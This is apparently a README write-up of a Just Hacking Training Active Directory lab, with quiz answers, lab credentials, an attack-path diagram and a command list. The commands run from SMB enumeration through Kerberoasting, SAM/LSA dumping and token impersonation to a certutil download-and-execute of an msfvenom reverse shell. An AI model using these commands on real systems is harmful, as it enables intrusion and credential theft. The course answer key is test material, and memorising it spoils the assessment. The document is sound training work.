<div align="center">

<img src="assets/screenshots/01-original-live-session.png" alt="Original live Kali terminal from the JHT HAL NetExec lab showing NetExec output against FS01" width="920"/>

# HAL – NetExec — JHT Walkthrough

**SMB enumeration → BloodHound → Kerberoasting → MSSQL → FS01 administrator → Domain Admin impersonation → callback**

[![Platform](https://img.shields.io/badge/PLATFORM-Just%20Hacking%20Training-7c3aed?style=for-the-badge)](https://www.justhacking.com/hackalong/hal-netexec/)
[![Lab](https://img.shields.io/badge/LAB-HAL%20NetExec-f59e0b?style=for-the-badge)](https://learn.justhacking.com/courses/b6ce7e4c-5748-4272-b776-c400481791f6)
[![Domain](https://img.shields.io/badge/DOMAIN-netexec.lab-0ea5e9?style=for-the-badge)](#)
[![Progress](https://img.shields.io/badge/PROGRESS-26%20of%2026%20%C2%B7%20callback%20as%20Domain%20Admin-22c55e?style=for-the-badge)](#lesson-status)
[![Author](https://img.shields.io/badge/AUTHOR-Sharat%20S%20Unnithan-111827?style=for-the-badge&logo=github)](https://github.com/SHARAT-S-UNNITHAN)

**Domain:** `netexec.lab` · **DC01:** `10.1.91.233` · **FS01:** `10.1.131.22` · **SQL01:** `10.1.175.26`  
**Attacker:** Kali Linux VPN `10.200.154.2`  
**Dates:** 2026-12-30 (lessons 1–20 + first LSA capture) · 2026-12-31 (live lessons 21–26)  
**Author:** [Sharat S Unnithan](https://github.com/SHARAT-S-UNNITHAN)

[Full Walkthrough](WALKTHROUGH.md) · [Live Continuation Log](CONTINUATION.md) · [Reproduction Guide](Guide.md) · [Complete Answer Key](answers.txt) · [Plain-text Walkthrough](HAL-NetExec_Walkthrough.txt) · [Evidence](evidence/)

</div>

---

> **Lab-only data:** every account, password, hash, and BloodHound export in this repository belongs to an isolated, authorized JHT training lab. Do not reuse them anywhere else.

## Complete Answer Key

The full lesson-by-lesson key with sources and evidence paths is in [`answers.txt`](answers.txt).

### Course Quiz Answers (14 Exact Questions)

These are all 14 free-text quiz questions in the JHT HAL - NetExec course, with the accepted answers. The course uses fuzzy matching; where the recorded submission differed, it is noted below.

| Lesson | Exact course question | Accepted answer | Evidence |
|---:|---|---|---|
| 7 | What is the name of the non-default share that you have READ access to as a guest? | `Everyone` | `evidence/01-orientation-and-enumeration/users-policy-shares.txt` |
| 7 | What is the name of the non-default share that you DO NOT have access to as a guest? | `Secret` | `evidence/01-orientation-and-enumeration/users-policy-shares.txt` |
| 8 | What is the absolute path of the directory that share-file metadata gets saved to? Do not include the JSON filename. | `/tmp/nxc_spider_plus` | `evidence/01-orientation-and-enumeration/share-contents.txt` |
| 9 | What is the username for the user that has a leaked password in the description field? Enter just the username in the first name, last initial format that is used throughout the environment. | `johnh` | `evidence/01-orientation-and-enumeration/users-policy-shares.txt` |
| 9 | What is this user's password, as noted in the description field? | `plzsubscribe` | `evidence/01-orientation-and-enumeration/users-policy-shares.txt` |
| 9 | What is the hostname of the machine that returned the list of users? | `DC01` | `evidence/01-orientation-and-enumeration/hosts-and-shares.txt` |
| 14 | What irregular domain user is found kerberoastable, from Bloodhound's search? | `sqlsvc@netexec.lab` (case-insensitive; submitted `SQLSVC@NETEXEC.LAB`) | `evidence/03-kerberoasting-and-mssql/kerberoastable.txt` |
| 16 | What is the plaintext password cracked by John the Ripper? | `letme1n` (course stored answer; submitted `letmein` accepted by fuzzy matching) | `evidence/03-kerberoasting-and-mssql/kerberoast-and-crack.txt` |
| 18 | What is the name of the non-default database that piques our interest? | `users` | `evidence/03-kerberoasting-and-mssql/mssql.txt` |
| 18 | What is the name of the single table inside of this database? | `credentials` | `evidence/03-kerberoasting-and-mssql/mssql.txt` |
| 18 | What is the username of the newly discovered account? | `benjaminm` | `evidence/03-kerberoasting-and-mssql/mssql.txt` |
| 18 | What is the password of the newly discovered account? | `w5gzI6&xx%aBqZC^GZ` | `evidence/03-kerberoasting-and-mssql/mssql.txt` |
| 19 | What's the name of the domain group that this newly compromised domain user is a part of? Remember this for later! | `FSAdmins` | `evidence/04-fs01/ldap-memberships.txt` |
| 21 | What is the username of the logged in user from the domain controller? | `johna` | `evidence/05-impersonation/live-johna-logon.txt` |

### Lesson-by-Lesson Quick Reference

| Lesson | Topic | Answer / result | Evidence |
|---:|---|---|---|
| 1 | Introduction | Orientation only; no scored answer | `WALKTHROUGH.md` |
| 2 | JHT Support | Orientation only; no lab action or scored answer | `WALKTHROUGH.md` |
| 3 | NetExec Overview | Tool background only; no scored answer | `WALKTHROUGH.md` |
| 4 | Lab Virtual Machines | Kali `10.200.154.2`; DC01 `10.1.91.233`; FS01 `10.1.131.22`; SQL01 `10.1.175.26`; domain `netexec.lab` | `evidence/01-orientation-and-enumeration/hosts-and-shares.txt` |
| 5 | VM Control Panel | Start, stop, and reset disposable lab VMs; no scored answer | `WALKTHROUGH.md` |
| 6 | Enumerating Hosts | DC01 `10.1.91.233` (DC, signing True, SMBv1 False); FS01 `10.1.131.22` (signing False, SMBv1 False); SQL01 `10.1.175.26` (Server 2016, signing False, SMBv1 True) | `evidence/01-orientation-and-enumeration/hosts-and-shares.txt` |
| 7 | Finding SMB Shares | Null share enum denied `STATUS_ACCESS_DENIED`; FS01 shares `ADMIN$`, `C$`, `Everyone` READ, `IPC$` READ, `Secret` READ,WRITE | `evidence/01-orientation-and-enumeration/hosts-and-shares.txt`, `users-policy-shares.txt` |
| 8 | Dumping Share Contents | `Everyone` empty; `Secret` has `note.txt` (39 bytes): `Remember to unmount the secret share!` | `evidence/01-orientation-and-enumeration/share-contents.txt`, `secret-note.txt` |
| 9 | Finding Users | 26 users; `johnh` description leaks `plzsubscribe`; `johna` description `John Admin`; no minimum length, complexity, or lockout threshold | `evidence/01-orientation-and-enumeration/users-policy-shares.txt` |
| 10 | Validating Credentials | `johnh:plzsubscribe` valid on DC01; no `Pwn3d!` | `evidence/01-orientation-and-enumeration/users-policy-shares.txt` |
| 11 | Starting BloodHound | BloodHound CE at `http://localhost:8080`; login `bloodhound-admin` / `bloodhound-password`; no data before import | `WALKTHROUGH.md` |
| 12 | Setting up DNS | Skipped; DNS already worked; only DC01 has TCP 53 open; collection used `--dns-server 10.1.91.233` | `evidence/02-bloodhound/bloodhound-collection.txt` |
| 13 | BloodHound Loot via NetExec | Collection completed; 33 certificate templates and 1 Enterprise CA | `evidence/02-bloodhound/bloodhound-collection.txt`, `evidence/06-continuation/adcs-offline-review.txt` |
| 14 | Finding Kerberoastable Users | `sqlsvc` with SPN `MSSQLSvc/fs01.netexec.lab:1433`; `krbtgt` disabled and skipped | `evidence/03-kerberoasting-and-mssql/kerberoast-and-crack.txt` |
| 15 | Kerberoasting with NetExec | RC4 TGS-REP hash for `sqlsvc`; one record returned | `evidence/03-kerberoasting-and-mssql/kerberoast-and-crack.txt` |
| 16 | Cracking the Hash | `letme1n` (`sqlsvc:letme1n`) via Hashcat mode 13100 | `evidence/03-kerberoasting-and-mssql/kerberoast-and-crack.txt` |
| 17 | Accessing the Database | SQL01 `10.1.175.26:1433`; SQL Server 2022 RTM `16.0.1000`; `sqlsvc:letme1n` valid | `evidence/03-kerberoasting-and-mssql/mssql.txt` |
| 18 | Dumping Data | Database `users`; table `credentials`; row `benjaminm` / `w5gzI6&xx%aBqZC^GZ` | `evidence/03-kerberoasting-and-mssql/mssql.txt` |
| 19 | Revisiting BloodHound | `benjaminm` in `FSAdmins`; `johna` and `Administrator` in `Domain Admins` | `evidence/04-fs01/ldap-memberships.txt` |
| 20 | Owning FS01 | `benjaminm` local admin on FS01 (`Pwn3d!`); local Administrators: `Administrator`, `NETEXEC\Domain Admins`, `NETEXEC\FSAdmins`; 4 SAM hashes dumped | `evidence/04-fs01/fs01-foothold.txt` |
| 21 | Impersonating an Admin | `johna`; RDP from `10.1.91.233`; session ID 2; High-integrity token ID 7; impersonated `whoami` = `netexec\johna` | `evidence/05-impersonation/live-johna-logon.txt`, `evidence/06-continuation/impersonate-whoami.txt` |
| 22 | Reverse Shell Payload Setup | `windows/x64/shell_reverse_tcp`, LHOST `10.200.154.2`, LPORT `4444`; `/tmp/hal-shell.exe`, 7,680 bytes, SHA-256 `d5fa3e095eedb94a065c17c95e0cafd597d27a95fc564f11ff8035ff433eca02` | `evidence/06-continuation/payload-generation.txt` |
| 23 | Metasploit Listener Setup | `exploit/multi/handler` with same payload, LHOST, and LPORT; `ExitOnSession false` | `evidence/06-continuation/handler.rc`, `metasploit-callback.txt` |
| 24 | Hosting Our Payload | HTTP server on port `8080`; FS01 downloaded to `C:\Windows\Temp\hal-shell.exe`; triggered via `-M impersonate -o 'TOKEN=7'` | `evidence/06-continuation/http-server.log`, `trigger-callback.txt` |
| 25 | Getting our Callback | Session 1, `shell x64/windows`, from `10.1.131.22:50012`; Windows `10.0.17763.5458`; `whoami` = `netexec\johna`; `hostname` = `fs01`; `NETEXEC\Domain Admins`, `BUILTIN\Administrators`; High integrity | `evidence/06-continuation/metasploit-callback.txt` |
| 26 | You win! | Objective complete; no separate flag captured beyond callback and system proof | `evidence/06-continuation/metasploit-callback.txt` |

## Lesson Status

| Lessons | Status |
|---|---|
| 1–5 | Orientation and lab setup — complete |
| 6–10 | Host discovery, SMB shares, users, credential validation — complete |
| 11–13 | BloodHound startup, skipped DNS setup, data collection — complete |
| 14–20 | Kerberoasting, Hashcat, MSSQL, `benjaminm`, FS01 admin — complete |
| 21 | Impersonating an Admin — **complete**; live RDP session from DC01, token 7 impersonation as `johna` |
| 22–26 | Payload, listener, HTTP hosting, callback, win — **complete**; Metasploit session as `netexec\johna` in `Domain Admins` on `fs01` |

## Attack Path

```mermaid
flowchart LR
    A["johnh:plzsubscribe<br/>SMB user description"] --> B["FS01 shares<br/>Everyone · Secret"]
    B --> C["BloodHound collection<br/>33 cert templates · 1 CA"]
    C --> D["sqlsvc SPN<br/>MSSQLSvc/fs01.netexec.lab:1433"]
    D --> E["TGS-REP hash<br/>Kerberoast"]
    E --> F["hashcat -m 13100<br/>sqlsvc:letme1n"]
    F --> G["SQL01 MSSQL<br/>10.1.175.26:1433"]
    G --> H["users.dbo.credentials<br/>benjaminm:w5gzI6&xx%aBqZC^GZ"]
    H --> I["FSAdmins<br/>local admin on FS01"]
    I --> J["FS01 Pwn3d!<br/>SAM dumped"]
    J --> K["FS01 LSA secrets<br/>johna DCC2 cached credential"]
    K --> L["Live RDP session from DC01<br/>NETEXEC\\johna + token ID 7"]
    L --> M["msfvenom + HTTP + Metasploit<br/>impersonate token 7"]
    M --> N["Callback: fs01 as netexec\\johna<br/>Domain Admins · High integrity"]
    N --> O["Lesson 26: You win!"]
```

## Credentials Matrix

| User | Password | Access / Source |
|---|---|---|
| `johnh` | `plzsubscribe` | Domain user; password leaked in SMB `description` |
| `sqlsvc` | `letme1n` | Kerberoasted and cracked; valid MSSQL login on SQL01 |
| `benjaminm` | `w5gzI6&xx%aBqZC^GZ` | Plaintext in `users.dbo.credentials`; `FSAdmins`; local admin on FS01 |
| `johna` | Not recovered | Domain Admin; lesson 21 answer. Impersonated live via High-integrity token ID 7 (`-M impersonate -o TOKEN=7 EXEC=...`); callback landed as `netexec\johna` on `fs01` |

## Hosts

| Host | IP | Role | Notes |
|---|---|---|---|
| Kali | `10.200.154.2` | Attacker | NetExec, Impacket, Hashcat, BloodHound CE |
| DC01 | `10.1.91.233` | Domain Controller | DNS 53, LDAP 389, SMB 445; signing enabled; null auth enabled |
| FS01 | `10.1.131.22` | File Server | SMB 445; signing disabled; null auth enabled |
| SQL01 | `10.1.175.26` | SQL Server | MSSQL 1433; SQL Server 2016 / 2022 RTM 16.0.1000 |
| ADCS01 | `adcs01.netexec.lab` | Enterprise CA host | Named in BloodHound ADCS data; not in the original three-host map |

## BloodHound Findings

| Finding | Evidence |
|---|---|
| Domain Admins members | `johna`, `Administrator` |
| FSAdmins member | `benjaminm` |
| Kerberoastable accounts | `sqlsvc` (`MSSQLSvc/fs01.netexec.lab:1433`); `krbtgt` is disabled |
| FS01 local Administrators | `Administrator`, `NETEXEC\Domain Admins`, `NETEXEC\FSAdmins` |
| Sessions in ZIP | FS01, SQL01 and DC01 all have zero collected sessions (export captured before the RDP session appeared) |
| Live session found later | `NETEXEC\johna` RDP from `10.1.91.233` (DC01), session ID 2, Active; token ID 7 High integrity |
| FS01 cached domain credentials | `labadmin`, `benjaminm`, and `johna` DCC2 hashes in LSA secrets |
| LocalAdmins in ZIP | Not populated/null; live `net localgroup Administrators` shows `Domain Admins` and `FSAdmins` |
| ADCS | 33 templates, 1 Enterprise CA (`NETEXEC-ADCS01-CA@NETEXEC.LAB`) |
| ESC paths | **None confirmed.** 11 templates set `EnrolleeSuppliesSubject`, but none combine it with an auth EKU and a low-privileged `Enroll` ACE; Certipy was not run live |

## Screenshots

<table>
  <tr>
    <td width="50%" valign="top">
      <img src="assets/screenshots/01-original-live-session.png" alt="Original live desktop screenshot of the lab terminal during FS01 enumeration"/>
      <br/><sub><b>Original live session</b> — native desktop capture of the Kali terminal during FS01 enumeration.</sub>
    </td>
    <td width="50%" valign="top">
      <img src="assets/screenshots/02-kerberoast-and-crack-rendered.png" alt="Rendered screenshot of the sqlsvc Kerberoast and Hashcat crack output"/>
      <br/><sub><b>Kerberoast → letme1n</b> — rendered from the saved transcript; not a native screen capture.</sub>
    </td>
  </tr>
  <tr>
    <td width="50%" valign="top">
      <img src="assets/screenshots/03-fs01-foothold-rendered.png" alt="Rendered screenshot of FS01 foothold, local Administrators, logged-on users and SAM dump"/>
      <br/><sub><b>Owning FS01</b> — `Pwn3d!`, local Administrators, initial logged-on check, SAM hashes.</sub>
    </td>
    <td width="50%" valign="top">
      <img src="assets/screenshots/04-mssql-dump-rendered.png" alt="Rendered screenshot of SQL01 users database credentials table"/>
      <br/><sub><b>MSSQL data dump</b> — `users` database → `credentials` table → `benjaminm`.</sub>
    </td>
  </tr>
  <tr>
    <td width="50%" valign="top">
      <img src="assets/screenshots/06-johna-logon-and-impersonate-rendered.png" alt="Rendered screenshot of johna RDP session from DC01 and token impersonation as NETEXEC/johna"/>
      <br/><sub><b>Lesson 21 — Impersonating an Admin</b> — live `NETEXEC\johna` RDP from DC01, token ID 7, `whoami` → `netexec\johna`.</sub>
    </td>
    <td width="50%" valign="top">
      <img src="assets/screenshots/08-payload-http-trigger-rendered.png" alt="Rendered screenshot of payload generation, HTTP download and impersonated execution trigger"/>
      <br/><sub><b>Lessons 22–24 — Payload, hosting, trigger</b> — `msfvenom`, HTTP GET from `10.1.131.22`, impersonated `certutil` execution.</sub>
    </td>
  </tr>
  <tr>
    <td width="50%" colspan="2" valign="top">
      <img src="assets/screenshots/07-callback-domain-admin-rendered.png" alt="Rendered screenshot of Metasploit callback as NETEXEC/johna with Domain Admins and High integrity"/>
      <br/><sub><b>Lessons 25–26 — Callback and win</b> — Metasploit shell session 1 from `10.1.131.22`, `whoami` = `netexec\johna`, `hostname` = `fs01`, `NETEXEC\Domain Admins`, High integrity.</sub>
    </td>
  </tr>
</table>

The native captures are labelled **original**. The remaining images are rendered from the saved raw transcripts and are labelled **rendered** so they are not mistaken for native screenshots.

## Key Findings

| # | Finding | Impact |
|---:|---|---|
| 1 | Password in SMB user description | Initial domain credentials without cracking |
| 2 | Over-permissive FS01 shares (`Secret`, `Everyone`) | Any domain user can read sensitive share names and `note.txt`; `benjaminm` gets write access |
| 3 | Weak Kerberoastable service password | `sqlsvc` TGS-REP cracked to `letme1n` |
| 4 | Plaintext credentials in SQL application database | `benjaminm` domain credentials recovered |
| 5 | `FSAdmins` is local admin on FS01 | `benjaminm` becomes local administrator on FS01 |
| 6 | Domain Admin RDP session (`johna`) exposed on FS01 | High-integrity token impersonation led to a reverse-shell callback as `netexec\johna` in `Domain Admins` |
| 7 | Cached Domain Admin credential (`johna` DCC2) left on FS01 | Offline cracking risk even when the admin is not logged on |
| 8 | ADCS surface reviewed offline | 33 templates and 1 CA; 11 set `EnrolleeSuppliesSubject` but none combine it with auth EKU + low-priv `Enroll`; no ESC confirmed without Certipy |

## Hero Commands

```bash
# Initial SMB discovery
nxc smb 10.1.91.233 10.1.131.22 10.1.175.26
nxc smb 10.1.91.233 -u '' -p '' --users
nxc smb 10.1.131.22 -u 'johnh' -p 'plzsubscribe' --shares
nxc smb 10.1.131.22 -u 'johnh' -p 'plzsubscribe' --share Secret --dir

# BloodHound and Kerberoasting
nxc ldap 10.1.91.233 -u 'johnh' -p 'plzsubscribe' --bloodhound --collection All --dns-server 10.1.91.233
nxc ldap 10.1.91.233 -u 'johnh' -p 'plzsubscribe' --kerberoasting ./kerberoastable.txt
hashcat -m 13100 kerberoastable.txt /usr/share/wordlists/rockyou.txt

# SQL01
nxc mssql 10.1.175.26 -u 'sqlsvc' -p 'letme1n'
impacket-mssqlclient netexec.lab/sqlsvc:letme1n@10.1.175.26 -windows-auth

# FS01
nxc smb 10.1.131.22 -u 'benjaminm' -p 'w5gzI6&xx%aBqZC^GZ'
nxc smb 10.1.131.22 -u 'benjaminm' -p 'w5gzI6&xx%aBqZC^GZ' -X 'net localgroup Administrators'
nxc smb 10.1.131.22 -u 'benjaminm' -p 'w5gzI6&xx%aBqZC^GZ' --loggedon-users
nxc smb 10.1.131.22 -u 'benjaminm' -p 'w5gzI6&xx%aBqZC^GZ' --sam
nxc smb 10.1.131.22 -u 'benjaminm' -p 'w5gzI6&xx%aBqZC^GZ' --lsa

# Lesson 21 — johna RDP session from DC01 + token impersonation
nxc smb 10.1.131.22 -u 'benjaminm' -p 'w5gzI6&xx%aBqZC^GZ' --loggedon-users
nxc smb 10.1.131.22 -u 'benjaminm' -p 'w5gzI6&xx%aBqZC^GZ' --qwinsta
nxc smb 10.1.131.22 -u 'benjaminm' -p 'w5gzI6&xx%aBqZC^GZ' -M impersonate
nxc smb 10.1.131.22 -u 'benjaminm' -p 'w5gzI6&xx%aBqZC^GZ' -M impersonate -o 'TOKEN=7' 'EXEC=whoami'

# Lessons 22–26 — payload, HTTP hosting, Metasploit handler, callback
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.200.154.2 LPORT=4444 -f exe -o /tmp/hal-shell.exe
python3 -m http.server 8080 --directory /tmp
msfconsole -q -r /tmp/hal-handler2.rc
nxc smb 10.1.131.22 -u 'benjaminm' -p 'w5gzI6&xx%aBqZC^GZ' -M impersonate -o 'TOKEN=7' \
  'EXEC=cmd.exe /c certutil -urlcache -split -f http://10.200.154.2:8080/hal-shell.exe C:\Windows\Temp\hal-shell.exe & C:\Windows\Temp\hal-shell.exe'
```

## References

- [JHT — HAL – NetExec](https://www.justhacking.com/hackalong/hal-netexec/)
- [JHT course — HAL – NetExec Training Lab](https://learn.justhacking.com/courses/b6ce7e4c-5748-4272-b776-c400481791f6)
- [John Hammond — How Hackers Compromise BIG Networks (with NetExec)](https://www.youtube.com/watch?v=3SQMZzb4CnM)
- [NetExec Wiki](https://www.netexec.wiki/)
- [BloodHound documentation](https://bloodhound.specterops.io/)

This repository contains original notes and captures. It does not redistribute JHT’s lesson screenshots or course text.
